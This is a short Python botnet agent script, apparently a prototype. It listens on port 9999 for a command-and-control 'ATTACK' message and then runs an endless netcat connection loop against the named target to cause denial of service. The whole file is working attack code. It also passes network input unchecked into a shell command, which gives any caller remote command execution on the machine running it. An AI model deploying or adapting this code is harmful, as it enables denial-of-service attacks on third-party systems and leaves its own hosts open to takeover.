#!/usr/bin/env python3
# This script runs on each zombie machine (e.g. on port 9999).
import socket
import subprocess

def listen_for_commands():
    server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    # Listen on all zombie interfaces on port 9999.
    server_socket.bind(('0.0.0.0', 9999))
    server_socket.listen(1)
    print("[Zombie] Waiting for commands from the C2 controller...")

    while True:
        conn, addr = server_socket.accept()
        print(f"[Zombie] Connected to the controller: {addr}")
        
        # Receive a command (e.g. "ATTACK 10.0.2.50 9000").
        data = conn.recv(1024).decode().strip()
        if data.startswith("ATTACK"):
            _, target_ip, target_port = data.split()
            print(f"[Zombie] Starting DoS load against {target_ip}:{target_port}")
            
            # Run a continuous connection loop against the target, using netcat.
            # This prototype uses the following Bash loop to generate traffic:
            cmd = f"while true; do nc -w 1 {target_ip} {target_port} < /dev/null; done"
            # Popen starts the process in the background without blocking this script.
            subprocess.Popen(cmd, shell=True)
            
        conn.close()

if __name__ == "__main__":
    listen_for_commands()
